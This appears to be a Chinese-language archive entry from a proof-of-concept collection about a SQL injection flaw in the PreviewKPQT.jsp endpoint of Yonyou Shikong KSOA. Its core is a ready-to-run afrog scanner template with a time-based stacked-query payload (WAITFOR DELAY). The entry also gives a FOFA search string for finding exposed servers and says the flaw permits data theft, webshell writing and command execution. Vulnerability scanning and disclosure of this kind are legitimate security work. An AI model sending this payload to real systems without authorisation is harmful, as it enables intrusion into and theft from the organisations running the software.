---
title: 'yonyou-ksoa-previewkpqt-sqli: 用友时空KSOA系统接口PreviewKPQT.jsp-SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友时空KSOA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/
biupoc_url: https://poc.biu.life/ti/kXxctTKNnSBn6bA472I-v5n2DoJCBJkZdSx6kOifjOFZ_PeAZ8JE4JgTkDJbgbOWtDtLCzR95H_4iBBePDwpPX8ryHizX4dZEszii12F9QR97tP3gS2Yp44sOdGJ9jH8nL2GsCjp1m5FckrlnuqrDA
references:
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3PreviewKPQT.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2997650.html
- https://cn-sec.com/archives/3005447.html
- https://cn-sec.com/archives/3009743.html
- https://cn-sec.com/archives/3935356.html
- http://wwlib.cn/index.php/artread/artid/14846.html
- https://git.masonliu.com/MasonLiu/Poc_Scanner/raw/branch/main/poc/OA-Poc/KSOA-PreviewKPQT-SQL.yaml
- https://www.cnblogs.com/fengzun/articles/18335753
---

# yonyou-ksoa-previewkpqt-sqli: 用友时空KSOA系统接口PreviewKPQT.jsp-SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kXxctTKNnSBn6bA472I-v5n2DoJCBJkZdSx6kOifjOFZ_PeAZ8JE4JgTkDJbgbOWtDtLCzR95H_4iBBePDwpPX8ryHizX4dZEszii12F9QR97tP3gS2Yp44sOdGJ9jH8nL2GsCjp1m5FckrlnuqrDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友时空KSOA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友时空KSOA接口 /kp/PreviewKPQT.jsp 接口存在SQL注入漏洞，黑客可以利用该漏洞执行任意SQL语句，如查询数据、下载数据、写入webshell、执行系统命令以及绕过登录限制等。fofa: app="用友-时空KSOA"

## PoC

```yaml
id: yonyou-ksoa-previewkpqt-sqli

info:
  name: 用友时空KSOA系统接口PreviewKPQT.jsp-SQL注入漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    用友时空KSOA接口 /kp/PreviewKPQT.jsp 接口存在SQL注入漏洞，黑客可以利用该漏洞执行任意SQL语句，如查询数据、下载数据、写入webshell、执行系统命令以及绕过登录限制等。
    fofa: app="用友-时空KSOA"
  reference:
    - https://blog.csdn.net/holyxp/article/details/132310244
  tags: yonyou,sqli
  created: 2025/03/21

rules:
  r0:
    request:
      method: GET
      path: /kp/PreviewKPQT.jsp?KPQTID=1%27%3BWAITFOR+DELAY+%270%3A0%3A5%27--
    expression: |
      response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r1:
    request:
      method: GET
      path: /kp/PreviewKPQT.jsp?KPQTID=1%27%3BWAITFOR+DELAY+%270%3A0%3A10%27--
    expression: |
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r2:
    request:
      method: GET
      path: /kp/PreviewKPQT.jsp?KPQTID=1%27%3BWAITFOR+DELAY+%270%3A0%3A5%27--
    expression: |
      response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r3:
    request:
      method: GET
      path: /kp/PreviewKPQT.jsp?KPQTID=1%27%3BWAITFOR+DELAY+%270%3A0%3A10%27--
    expression: |
      response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_yonyou-ksoa-previewkpqt-sqli-用友时空ksoa系统接口previewkpqt-jsp-sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-ksoa-previewkpqt-sqli-用友时空ksoa系统接口previewkpqt-jsp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3PreviewKPQT.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2997650.html
- https://cn-sec.com/archives/3005447.html
- https://cn-sec.com/archives/3009743.html
- https://cn-sec.com/archives/3935356.html
- http://wwlib.cn/index.php/artread/artid/14846.html
- https://git.masonliu.com/MasonLiu/Poc_Scanner/raw/branch/main/poc/OA-Poc/KSOA-PreviewKPQT-SQL.yaml
- https://www.cnblogs.com/fengzun/articles/18335753
